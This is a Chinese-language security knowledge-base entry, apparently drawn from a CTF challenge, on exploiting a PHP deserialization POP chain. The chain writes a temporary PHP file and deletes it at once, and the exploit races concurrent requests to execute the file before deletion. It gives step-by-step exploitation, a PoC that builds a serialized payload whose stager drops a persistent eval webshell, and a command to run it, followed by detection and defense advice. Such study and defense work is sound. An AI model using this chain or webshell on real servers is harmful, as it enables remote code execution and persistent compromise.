---
id: web-php-deserialization-write-unlink-transient-file-race-rce
title: PHP 反序列化 POP 链写入临时 PHP 文件后立即 unlink：并发请求抢在删除前访问执行
type: scenario
domain: web
path: web/php/deserialization
technique: php-deser-pop-write-then-unlink-race-exec
tags:
- php
- deserialization
- pop-chain
- race-condition
- unlink
- file-write
- temporary-file
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1108
  verified_at: '2026-12-13T02:45:37+08:00'
  notes: 已对照原文臭皮吹泡泡源码与全部6图核对；链study析构echo到ctf __toString到callable数组调用get_flag，file_put_contents code.php后echo再unlink，窗口竞争与stager写法与原文一致；删除正文中的CTF泛称；原文未演示竞争成功截图属未验证点
url: /docs/web/php/deserialization/web-php-deserialization-write-unlink-transient-file-race-rce/
draft: false
kb_aliases:
- 写后即删竞争
- unlink 前抢窗口执行
- 临时 PHP 文件竞争 getshell
- POP 链写文件删除竞争
- 反序列化临时文件竞态
---

## 一句话结论

当反序列化 POP 链的 sink 先把攻击者控制的内容写入一个路径可预测、Web 可访问的 PHP 文件，随后在同一函数里立即 `unlink` 删除时，可以并发发送两条请求——一条触发写/删链路，一条在写与删之间的窗口内访问该临时文件——由 Web 服务器在删除前把文件当作 PHP 执行，从而绕开“文件无法持久留存”的限制；文件内容本身只需是一个会写出持久 webshell 的 stager。

## 原理

- **POP 链入口与魔术方法桥接**：`__destruct`（对象销毁时必然触发）里对属性做 `echo`/字符串拼接，会触发该属性对象的 `__toString`；`__toString` 内执行 `($this->ctf)(1)`——PHP 中 `[对象, '方法名']` 是合法 callable 数组，属性若被反序列化成这种数组，就等于调用了目标对象的任意公开方法。由此可跳过常规“找不到调用点”的限制，直达链尾的写文件方法。
- **sink 的写后即删**：链尾方法执行 `file_put_contents($tmpfile, $runcode)` 后马上 `unlink($tmpfile)`，文件只在磁盘上短暂存在。代码在写与删之间还有一次 `echo`（把可控属性拼进输出），输出/刷写会消耗一点时间，等价于人为把竞争窗口略微拉长。
- **为什么竞争能赢**：写与删发生在处理第一条请求的 PHP 进程里；Web 服务器（多进程/多线程 FPM、Apache prefork 等）可以同时处理第二条请求。只要第二条请求在 `unlink` 生效前完成对该路径的解析，PHP 就会把临时文件当脚本执行。文件被删后第二条请求若已打开/开始解析，执行仍会继续。
- **临时文件内容是 stager 而非 webshell**：写入内容为 `<?php #<payload>?>` 形式——`#` 注释掉首行剩余部分，换行后才是真正代码；stager 的职责是再写一个持久的 webshell（例如 `system('echo "<?php eval($_GET[1]);?>" > a.php')`），这样即使临时文件随后被删，攻击者仍获得了持久入口。
- **成立前提**：临时文件名固定/可预测（如相对路径 `code.php`，以脚本工作目录即 Web 根为基准），且该路径能被 Web 服务器直接访问并交给 PHP 解析；若不可直接访问，需要配合 LFI/包含点执行，竞争窗口会更苛刻。
- **为什么常见于代码审计场景**：写文件与删文件被写成“清理痕迹”逻辑，但忽略了写入到删除之间文件对同一 Web 根是短暂可执行的；`echo`、日志、异常分支都会无意中扩大窗口。

## 触发条件

- 应用对不可信输入执行 `unserialize`，且类定义中存在 `__destruct`/`__toString` 等魔术方法组成的链。
- 链中存在“把可控内容写入固定路径临时 PHP 文件后立即 `unlink`”的 sink；写与删之间最好有输出/耗时操作。
- 临时文件落在 Web 可访问目录（脚本工作目录/Web 根），且扩展名被 PHP 解析。
- 攻击者能并发发起请求（多线程/Burp 并发/HTTP/2 多路复用），并在窗口内命中文件。
- Web 服务器以多进程/多线程模型运行（单进程串行处理时并发无效）。

## 利用步骤

1. 读源码确认链：`__destruct` 的 `echo/拼接` → `__toString` → callable 数组调用 → 写临时文件 → `unlink`；记录临时文件相对路径与内容格式。
2. 构造序列化对象：`study.study = ctf 对象`；`ctf.ctf = [let_me 对象, 'get_flag']`；`let_me.let_me` 填 stager 代码（换行后执行、首行用 `#` 注释）；`time` 可填较长字符串（出现在 `echo` 中，可略增窗口）。
3. 序列化并 Base64 后提交到反序列化入口。
4. 准备并发：一个线程反复发送触发请求；另一个线程以更高频持续请求临时文件路径（如 `/code.php`），二者同时放包。
5. 抢到窗口后，stager 执行并写出持久 webshell（如 `a.php`）；随后访问 `a.php` 执行命令/读文件。
6. 失败时增大并发、重复触发（每次触发都会重新写/删），并确认路径与执行目录一致。

## PoC

```php
<?php
class study { public $study; public function __destruct(){ if($this->study=="happy"){ echo($this->study); } } }
class ctf { public $ctf; public function __tostring(){ ($this->ctf)(1); return "can can need"; } }
class let_me {
    public $let_me; public $time='123';
    public function get_flag(){
        $runcode = "<?php #".$this->let_me."?>";
        file_put_contents("code.php", $runcode);   // 临时文件固定在 Web 根
        echo ("we need more".$this->time);          // 拉长写-删窗口
        unlink("code.php");
    }
}
$a = new study();
$a->study = new ctf();
$c = new let_me();
$c->let_me = "\nsystem('echo \"<?php eval(\\$_GET[1]);?>\" >a.php');";
$a->study->ctf = array($c, "get_flag");           // callable 数组直达 get_flag
echo base64_encode(serialize($a));
```

```text
# 并发（示意）：线程A 循环提交上面的 base64；线程B 循环 GET http://target/code.php
# 命中窗口后 code.php 执行，写出 a.php；访问 /a.php?1=system('id');
```

## 变体与关联

- 变体：`unlink` 换成 `rename` 到不可访问目录、`chmod` 后延时删除、或写临时文件后用 `include` 执行；Windows 上删除挂起的文件仍可在句柄释放前被读取。
- 变体：临时路径不在 Web 根时，可用同站 LFI/文件包含点执行（[[web-php-rce-webshell-simulated-taint-write-then-include]] 的写后包含思路），但需在窗口内完成包含。
- 关联：callable 数组/可变函数桥接见 [[web-php-deserialization-unserialize-get-variable-function-array-shift-callable]]、[[web-php-deserialization-call-variable-class-method-reflection-invokeargs]]；文件写入类 sink 见 [[web-php-deserialization-ziparchive-overwrite-file-delete]]。
- 边界：临时文件不 Web 可访问、Web 服务器串行处理请求、或写删之间没有可用的时间窗口（如 opcache/文件锁导致第二条请求解析失败）时，竞争失败；多数情况下多并发+多次触发可成功。
- 防御差异：把写文件路径移出 Web 根、使用随机文件名、写入后不保留可执行扩展名即可根除。

## 检测与防御

- 禁止对不可信数据使用 `unserialize`；必须使用时用 `allowed_classes` 白名单并校验签名。
- 审计“写文件后立即删除”的 sink：不要写入 Web 根；临时文件名随机且扩展名不可执行；把写入与删除放在无法被外部命中的目录。
- 检测：同一时间窗内“触发反序列化的请求”与“访问未知 .php 路径的请求”成对出现；Web 目录出现瞬时新 .php 文件（文件系统审计/完整性监控）；stager 行为特征（一个 PHP 文件内容为写另一个 PHP 文件）。
- 加固：PHP-FPM 层限制对不存在/临时路径的请求频率；生产环境关闭 display_errors、缩小时序侧信道。
